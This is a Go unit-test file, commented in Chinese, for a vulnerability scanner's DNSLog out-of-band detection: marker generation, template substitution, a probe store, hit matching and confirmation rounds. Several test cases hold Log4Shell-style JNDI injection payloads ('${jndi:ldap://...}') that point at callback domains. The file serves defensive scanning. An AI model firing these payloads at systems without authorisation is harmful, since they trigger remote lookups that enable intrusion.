package scanVuln

import (
	"strings"
	"testing"

	conf "github.com/TestSecScanClient/confType"
)

// TestTaskDnsLogMarkerPrefix 验证任务级标记前缀：末尾 3 个字母数字、小写、非法字符过滤
func TestTaskDnsLogMarkerPrefix(t *testing.T) {
	cases := []struct {
		taskIde string
		want    string
	}{
		{"task-abc123", "123"},
		{"task-ABCD", "bcd"},
		{"vuln-019ec5bc-7b6a", "b6a"},
		{"ab", "ab"},
		{"", "t"},
		{"!!!", "t"},
		{"a!b@c#d", "bcd"},
	}
	for _, c := range cases {
		got := taskDnsLogMarkerPrefix(c.taskIde)
		if got != c.want {
			t.Errorf("taskDnsLogMarkerPrefix(%q) = %q, want %q", c.taskIde, got, c.want)
		}
	}
}

// TestStripDnsLogScheme 验证去除 http:// / https:// 前缀
func TestStripDnsLogScheme(t *testing.T) {
	cases := []struct {
		raw  string
		want string
	}{
		{"http://t*.dns.secscan.cn:81/aaa*", "t*.dns.secscan.cn:81/aaa*"},
		{"https://t*.dns.secscan.cn", "t*.dns.secscan.cn"},
		{"t*.dns.secscan.cn", "t*.dns.secscan.cn"},
		{"  http://x.com/path  ", "x.com/path"},
	}
	for _, c := range cases {
		if got := stripDnsLogScheme(c.raw); got != c.want {
			t.Errorf("stripDnsLogScheme(%q) = %q, want %q", c.raw, got, c.want)
		}
	}
}

// TestDnsLogStarTemplate 验证 TestSecScan → 反连域名 与 * → 标记 的替换
func TestDnsLogStarTemplate(t *testing.T) {
	payload := "${jndi:ldap://TestSecScan/index}"
	// 内置平台：DnsLogUrl
	starTpl := strings.ReplaceAll(payload, "TestSecScan", "ekvnwx*.dns.secscan.cn")
	if !strings.Contains(starTpl, "ekvnwx*") {
		t.Fatalf("内置平台替换失败: %s", starTpl)
	}
	final := strings.ReplaceAll(starTpl, "*", "123x3y2")
	if final != "${jndi:ldap://ekvnwx123x3y2.dns.secscan.cn/index}" {
		t.Fatalf("标记替换结果错误: %s", final)
	}

	// 自定义平台：PlatformUrl 去 scheme，多个 * 全部替换
	platform := stripDnsLogScheme("http://t*.dns.secscan.cn:81/aaa*")
	starTpl2 := strings.ReplaceAll(payload, "TestSecScan", platform)
	final2 := strings.ReplaceAll(starTpl2, "*", "abcx1y1")
	if final2 != "${jndi:ldap://tabcx1y1.dns.secscan.cn:81/aaaabcx1y1/index}" {
		t.Fatalf("自定义平台多 * 替换结果错误: %s", final2)
	}
}

// TestBuildDnsLogDomain 验证从带 * 模板提取反连域名
func TestBuildDnsLogDomain(t *testing.T) {
	cases := []struct {
		tpl    string
		marker string
		want   string
	}{
		{"${jndi:ldap://ekvnwx*.dns.secscan.cn/index}", "123x3y2", "ekvnwx123x3y2.dns.secscan.cn"},
		{"http://t*.dns.secscan.cn:81/aaa*", "abcx1y1", "tabcx1y1.dns.secscan.cn"},
		{"ftp://TestSecScan", "x1y1", ""}, // 无 *
	}
	for _, c := range cases {
		if got := buildDnsLogDomain(c.tpl, c.marker); got != c.want {
			t.Errorf("buildDnsLogDomain(%q, %q) = %q, want %q", c.tpl, c.marker, got, c.want)
		}
	}
}

// TestDnsLogProbeStore 验证存储：插入/查询/保留带 * 模板/500 条淘汰最旧
func TestDnsLogProbeStore(t *testing.T) {
	// 清空存储（测试隔离）
	dnsLogProbeStore.Lock()
	dnsLogProbeStore.items = nil
	dnsLogProbeStore.Unlock()

	first := newDnsLogProbe("111x1y1", "${jndi:ldap://a*.d.com/index}", "${jndi:ldap://a111x1y1.d.com/index}",
		"task-abc111", "http://target/", "query", []string{"id"})
	if first == "" {
		t.Fatal("newDnsLogProbe 应返回非空 ID")
	}
	rec := findDnsLogProbeByID(first)
	if rec == nil {
		t.Fatal("按 ID 查询失败")
	}
	if rec.StarTemplate != "${jndi:ldap://a*.d.com/index}" {
		t.Fatalf("应保留构造前带 * 模板, got %q", rec.StarTemplate)
	}
	if rec.DnsLogDomain != "a111x1y1.d.com" {
		t.Fatalf("反连域名提取错误, got %q", rec.DnsLogDomain)
	}
	byMarker := findDnsLogProbeByMarker("111x1y1")
	if byMarker == nil || byMarker.ID != first {
		t.Fatal("按标记查询失败")
	}

	// 压入 510 条验证淘汰到 500 且最旧被淘汰
	for i := 0; i < 509; i++ {
		m := "m" + strings.Repeat("0", len("000")) + "x1y1"
		newDnsLogProbe(m, "tpl", "constructed", "t", "u", "query", []string{"id"})
	}
	if got := dnsLogProbeStoreLen(); got != dnsLogProbeStoreCap {
		t.Fatalf("存储应保持 %d 条, got %d", dnsLogProbeStoreCap, got)
	}
	// 最早的 first 应已被淘汰
	if rec := findDnsLogProbeByID(first); rec != nil {
		t.Fatal("最旧记录应被淘汰")
	}
}

// TestQueryDnsLogHit 验证命中查询：QName 包含 / Payload 包含 / 未命中 / 大小写
func TestQueryDnsLogHit(t *testing.T) {
	conf.LTask.Lock()
	old := conf.GConf.POC.DnsLogPluginConfig.Hits
	conf.GConf.POC.DnsLogPluginConfig.Hits = []conf.DnsLogHit{
		{Kind: "dnslog", QName: "ekvnwx123x3y2.dns.secscan.cn", Payload: "123x3y2", SourceIP: "1.2.3.4"},
		{Kind: "dnslog", QName: "other.dns.secscan.cn", Payload: "some-payload"},
	}
	conf.LTask.Unlock()
	defer func() {
		conf.LTask.Lock()
		conf.GConf.POC.DnsLogPluginConfig.Hits = old
		conf.LTask.Unlock()
	}()

	if !queryDnsLogHit("123x3y2") {
		t.Fatal("QName/Payload 包含标记应命中")
	}
	if !queryDnsLogHit("some-payload") {
		t.Fatal("Payload 包含标记应命中")
	}
	// 按 ID 查询：构造一个探测记录后验证
	id := newDnsLogProbe("123x3y2", "${jndi:ldap://a*.d.com/index}", "${jndi:ldap://a123x3y2.d.com/index}",
		"task-abc123", "http://target/", "query", []string{"id"})
	if !queryDnsLogHitByID(id) {
		t.Fatal("按 ID 查询应命中")
	}
	if queryDnsLogHitByID("not-exist-id") {
		t.Fatal("不存在的 ID 不应命中")
	}
	if queryDnsLogHit("not-exist-marker") {
		t.Fatal("不存在的标记不应命中")
	}
	if queryDnsLogHit("") {
		t.Fatal("空标记不应命中")
	}
}

// TestFreshDnsLogRandom 验证确认轮随机串：长度、字符集、多次生成不重复
func TestFreshDnsLogRandom(t *testing.T) {
	if len(freshDnsLogRandom(0)) != 6 {
		t.Fatal("默认长度应为 6")
	}
	if len(freshDnsLogRandom(8)) != 8 {
		t.Fatal("指定长度不正确")
	}
	a := freshDnsLogRandom(10)
	b := freshDnsLogRandom(10)
	if a == b {
		t.Fatal("两次随机串不应相同")
	}
	for _, r := range a {
		if !strings.ContainsRune(dnsLogRandChars, r) {
			t.Fatalf("随机串包含非法字符 %q", r)
		}
	}
}

// TestDnsLogConfirmPayload 验证确认轮：新随机域名不含原标记（绕过 DNS 缓存）
func TestDnsLogConfirmPayload(t *testing.T) {
	starTpl := "${jndi:ldap://ekvnwx*.dns.secscan.cn/index}"
	fresh := freshDnsLogRandom(6)
	confirm := strings.ReplaceAll(starTpl, "*", fresh)
	if !strings.Contains(confirm, fresh) {
		t.Fatalf("确认 Payload 应包含新随机串: %s", confirm)
	}
	if strings.Contains(confirm, "x3y2") {
		t.Fatalf("确认 Payload 不应包含原标记: %s", confirm)
	}
	if strings.Contains(confirm, "*") {
		t.Fatalf("确认 Payload 不应残留 *: %s", confirm)
	}
}

// TestDnsLogMatchProbeByHit 验证命中记录回溯：按 QName/Payload 包含标记匹配最近 500 条探测
func TestDnsLogMatchProbeByHit(t *testing.T) {
	dnsLogProbeStore.Lock()
	dnsLogProbeStore.items = nil
	dnsLogProbeStore.Unlock()

	newDnsLogProbe("123x1y1", "${jndi:ldap://a*.d.com/index}", "${jndi:ldap://a123x1y1.d.com/index}",
		"task-abc123", "http://target/", "query", []string{"id"})

	hit := conf.DnsLogHit{Kind: "dnslog", QName: "a123x1y1.d.com", Payload: "123x1y1", SourceIP: "1.2.3.4"}
	rec := matchDnsLogProbeByHit(hit)
	if rec == nil || rec.Marker != "123x1y1" {
		t.Fatalf("QName 包含标记应回溯到探测, got %+v", rec)
	}
	if rec.StarTemplate != "${jndi:ldap://a*.d.com/index}" {
		t.Fatalf("应保留构造前带 * 模板: %q", rec.StarTemplate)
	}
	if matchDnsLogProbeByHit(conf.DnsLogHit{Kind: "dnslog", QName: "other.d.com"}) != nil {
		t.Fatal("不包含任何标记的命中不应匹配")
	}
}

// TestDnsLogHitFingerprint 验证命中记录指纹唯一性
func TestDnsLogHitFingerprint(t *testing.T) {
	h1 := conf.DnsLogHit{Kind: "dnslog", QName: "a.d.com", Payload: "p", SourceIP: "1.2.3.4", CreatedAt: "2026-08-18 10:00:00"}
	h2 := conf.DnsLogHit{Kind: "dnslog", QName: "a.d.com", Payload: "p", SourceIP: "1.2.3.4", CreatedAt: "2026-08-18 10:00:00"}
	h3 := h1
	h3.CreatedAt = "2026-08-18 10:00:01"
	if dnsLogHitFingerprint(h1) != dnsLogHitFingerprint(h2) {
		t.Fatal("相同记录指纹应一致")
	}
	if dnsLogHitFingerprint(h1) == dnsLogHitFingerprint(h3) {
		t.Fatal("不同记录指纹应不同")
	}
}

// TestDnsLogSeenHitDedupe 验证已处理命中指纹去重
func TestDnsLogSeenHitDedupe(t *testing.T) {
	dnsLogSeenHits.Lock()
	dnsLogSeenHits.items = nil
	dnsLogSeenHits.Unlock()

	if !markSeenDnsLogHit("fp-1") {
		t.Fatal("首次指纹应标记成功")
	}
	if markSeenDnsLogHit("fp-1") {
		t.Fatal("重复指纹应被去重")
	}
	if !markSeenDnsLogHit("fp-2") {
		t.Fatal("新指纹应标记成功")
	}
}

// TestDnsLogConfirmCAS 验证确认权抢占：防并发重复确认、失败后可重试、上报后不再确认
func TestDnsLogConfirmCAS(t *testing.T) {
	dnsLogProbeStore.Lock()
	dnsLogProbeStore.items = nil
	dnsLogProbeStore.Unlock()

	marker := "999x1y1"
	newDnsLogProbe(marker, "tpl", "constructed", "t", "u", "query", []string{"id"})

	if !tryStartDnsLogConfirm(marker) {
		t.Fatal("首次抢占确认权应成功")
	}
	if tryStartDnsLogConfirm(marker) {
		t.Fatal("确认进行中重复抢占应失败")
	}
	finishDnsLogConfirm(marker, false)
	if !tryStartDnsLogConfirm(marker) {
		t.Fatal("确认失败释放后应可重试")
	}
	finishDnsLogConfirm(marker, true)
	if tryStartDnsLogConfirm(marker) {
		t.Fatal("已确认上报后不应再触发确认")
	}
}

// TestDnsLogConfirmPhaseFilter 验证确认轮（Phase=confirm）的命中不会再次触发确认
func TestDnsLogConfirmPhaseFilter(t *testing.T) {
	dnsLogProbeStore.Lock()
	dnsLogProbeStore.items = nil
	dnsLogProbeStore.Unlock()

	newDnsLogProbe("abc123", "${jndi:ldap://a*.d.com/index}", "${jndi:ldap://aabc123.d.com/index}",
		"task-abc123", "http://target/", "query", []string{"id"})
	rec := findDnsLogProbeByMarker("abc123")
	if rec == nil || rec.Phase != dnsLogPhaseConfirm {
		t.Fatalf("newDnsLogProbe 应登记为确认轮阶段, got %+v", rec)
	}

	ProcessIncomingDnsLogHits(
		[]conf.DnsLogHit{{Kind: "dnslog", QName: "aabc123.d.com", Payload: "abc123"}},
		nil,
	)
	rec2 := findDnsLogProbeByMarker("abc123")
	if rec2.ConfirmStarted {
		t.Fatal("确认轮记录的命中不应触发再次确认")
	}
}

// TestDnsLogProbeBindsVulnIde 验证最近500条探测绑定 VulnIde，
// 且延迟确认按 VulnIde 现查漏洞模板（支持用户自定义 DNSlog YAML 模板）
func TestDnsLogProbeBindsVulnIde(t *testing.T) {
	dnsLogProbeStore.Lock()
	dnsLogProbeStore.items = nil
	dnsLogProbeStore.Unlock()

	conf.LTask.Lock()
	oldPoc := conf.GConf.POC.GoPoc
	conf.GConf.POC.GoPoc = map[string]conf.VulnFormYaml{
		"vuln-000008": {
			VulnIde: "vuln-000008", Name: "DNSLog反连检测", Enabled: true,
			PrivilegeVuln: 1, Level: "high",
		},
	}
	conf.LTask.Unlock()
	defer func() {
		conf.LTask.Lock()
		conf.GConf.POC.GoPoc = oldPoc
		conf.LTask.Unlock()
	}()

	// 按 VulnIde 现查漏洞模板
	f, ok := currentDnsLogVulnForm("vuln-000008")
	if !ok || f.Name != "DNSLog反连检测" {
		t.Fatalf("应按 VulnIde 查询到漏洞模板: %+v", f)
	}
	if _, ok := currentDnsLogVulnForm("vuln-999999"); ok {
		t.Fatal("不存在的 VulnIde 不应命中")
	}

	// 探测登记应绑定 VulnIde + 保存数据包快照
	form := conf.VulnFormYaml{VulnIde: "vuln-000008", Name: "DNSLog反连检测", Enabled: true, PrivilegeVuln: 1, Level: "high"}
	flow := conf.HttpCapturedFlow{URL: "http://target/", Method: "GET", Domain: "target"}
	scanner, err := NewScanner(ScannerOption{VulnForm: &form, Flow: &flow, TaskIde: "task-abc123", UUID: "scan-xxx"})
	if err != nil {
		t.Fatalf("创建 Scanner 失败: %v", err)
	}
	defer scanner.Close()

	target := &sqliTarget{ParamType: "query", ParamPath: []string{"id"}}
	id := scanner.newDnsLogScanProbe("123x1y1",
		"${jndi:ldap://a*.d.com/index}",
		"${jndi:ldap://a123x1y1.d.com/index}",
		target, "http://target/?id=x")
	rec := findDnsLogProbeByID(id)
	if rec == nil {
		t.Fatal("探测应登记成功")
	}
	if rec.VulnIde != "vuln-000008" {
		t.Fatalf("探测应绑定 VulnIde, got %q", rec.VulnIde)
	}
	if rec.Phase != dnsLogPhaseProbe {
		t.Fatalf("初始探测阶段应为 probe, got %q", rec.Phase)
	}
	if rec.FlowSnap == nil || rec.FlowSnap.URL != "http://target/" {
		t.Fatalf("应保存数据包快照: %+v", rec.FlowSnap)
	}
}

// TestExtractDnsLogRootFromPlatformUrl 验证从 GUI 平台 URL 提取根域名（从 * 后面开始）
func TestExtractDnsLogRootFromPlatformUrl(t *testing.T) {
	cases := []struct {
		url  string
		want string
	}{
		{"http://ak04tm*.dns.secscan.cn", "dns.secscan.cn"},
		{"http://t*.dns.secscan.cn:81/aaa*", "dns.secscan.cn"},
		{"http://*.dns.secscan.cn", "dns.secscan.cn"},
		{"http://dnslog.dns.secscan.cn", ""}, // 无 * → 无根域
		{"", ""},
	}
	for _, c := range cases {
		if got := extractDnsLogRootFromPlatformUrl(c.url); got != c.want {
			t.Errorf("extractDnsLogRootFromPlatformUrl(%q) = %q, want %q", c.url, got, c.want)
		}
	}
}

// TestPlatformDnsLogHost 验证无根域时退化的平台主机（去 scheme/端口/路径，去 *）
func TestPlatformDnsLogHost(t *testing.T) {
	cases := []struct {
		url  string
		want string
	}{
		{"http://dnslog.dns.secscan.cn", "dnslog.dns.secscan.cn"},
		{"https://dnslog.dns.secscan.cn:81/path", "dnslog.dns.secscan.cn"},
		{"dnslog.dns.secscan.cn", "dnslog.dns.secscan.cn"},
		{"", ""},
	}
	for _, c := range cases {
		if got := platformDnsLogHost(c.url); got != c.want {
			t.Errorf("platformDnsLogHost(%q) = %q, want %q", c.url, got, c.want)
		}
	}
}

// TestDnsLogOfflineStarTemplate 验证离线探测模板：TestSecScan → *.{root}，* 替换为 marker 后域名唯一
func TestDnsLogOfflineStarTemplate(t *testing.T) {
	root := extractDnsLogRootFromPlatformUrl("http://ak04tm*.dns.secscan.cn")
	if root != "dns.secscan.cn" {
		t.Fatalf("根域提取错误: %q", root)
	}
	starTpl := strings.ReplaceAll("${jndi:ldap://TestSecScan/index}", "TestSecScan", "*."+root)
	if starTpl != "${jndi:ldap://*.dns.secscan.cn/index}" {
		t.Fatalf("离线模板错误: %s", starTpl)
	}
	marker := freshDnsLogMarker(8)
	final := strings.ReplaceAll(starTpl, "*", marker)
	if !strings.Contains(final, marker+".dns.secscan.cn") {
		t.Fatalf("离线探测域名应包含 marker: %s", final)
	}
	// marker 不应以 v 开头（v 为 oracle check 保留前缀）
	if strings.HasPrefix(marker, "v") {
		t.Fatalf("离线 marker 不应以 v 开头: %s", marker)
	}
}
